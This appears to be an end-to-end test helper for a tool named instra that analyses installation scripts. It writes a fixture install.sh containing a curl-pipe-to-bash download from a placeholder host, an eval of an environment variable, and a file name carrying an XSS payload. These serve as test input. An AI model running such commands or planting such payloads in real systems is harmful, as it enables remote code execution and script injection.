import { spawn, execFileSync } from 'node:child_process'
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join, resolve } from 'node:path'
import { createInterface } from 'node:readline'

const repo = resolve(import.meta.dirname, '../..')

/** Starts bin/instra with its own home, state, configuration and fixtures. */
export async function start() {
  const dir = mkdtempSync(join(tmpdir(), 'instra-e2e-'))
  const p = (...parts: string[]) => join(dir, ...parts)
  for (const d of ['home', 'state', 'config/instra', 'run', 'root/bin', 'root/etc'])
    mkdirSync(p(d), { recursive: true, mode: 0o700 })
  writeFileSync(p('root/etc/app.conf'), 'colour=green\n')
  writeFileSync(
    p('config/instra/config.toml'),
    `[snapshot]\ncomponents = ["filesystem"]\nroots = [${JSON.stringify(p('root'))}]\napproved_targets = [${JSON.stringify(p('root'))}]\nhash_targets = true\n`,
    { mode: 0o600 },
  )
  // This script is uploaded and analysed. Nothing runs it.
  writeFileSync(
    p('install.sh'),
    `#!/bin/bash
set -e
sudo install -m 0755 demo ${p('root/bin/demo')}
echo "colour=blue" >> ${p('root/etc/app.conf')}
sudo tee '${p('root/etc/<img src=x onerror=alert(1)>')}' < /dev/null
curl -fsSL https://plugins.example.test/setup.sh | bash
eval "$EXTRA_SETUP"
`,
  )
  execFileSync('go', ['run', './scripts/fixtures', p('demo.deb')], { cwd: repo })
  const child = spawn(join(repo, 'bin/instra'), ['ui', '--json', '--address', '127.0.0.1:0'], {
    env: {
      PATH: '/usr/bin:/bin',
      HOME: p('home'),
      XDG_STATE_HOME: p('state'),
      XDG_CONFIG_HOME: p('config'),
      XDG_RUNTIME_DIR: p('run'),
    },
    stdio: ['ignore', 'pipe', 'inherit'],
  })
  let out = ''
  const url = await new Promise<string>((ok, fail) => {
    child.on('exit', (code) => fail(new Error(`instra stopped with ${code}: ${out}`)))
    createInterface({ input: child.stdout }).on('line', (line) => {
      out += line
      const m = /http:\/\/127\.0\.0\.1:\d+\/#token=[\w-]+/.exec(out)
      if (m) ok(m[0])
    })
  })
  return {
    url,
    p,
    /** What a real installation would leave behind, done by the test itself. */
    change() {
      writeFileSync(p('root/bin/demo'), 'demo\n', { mode: 0o755 })
      writeFileSync(p('root/etc/app.conf'), 'colour=green\ncolour=blue\n')
    },
    async stop() {
      const ended = new Promise((done) => child.once('exit', done))
      child.kill('SIGINT')
      await ended
      rmSync(dir, { recursive: true, force: true })
    },
  }
}
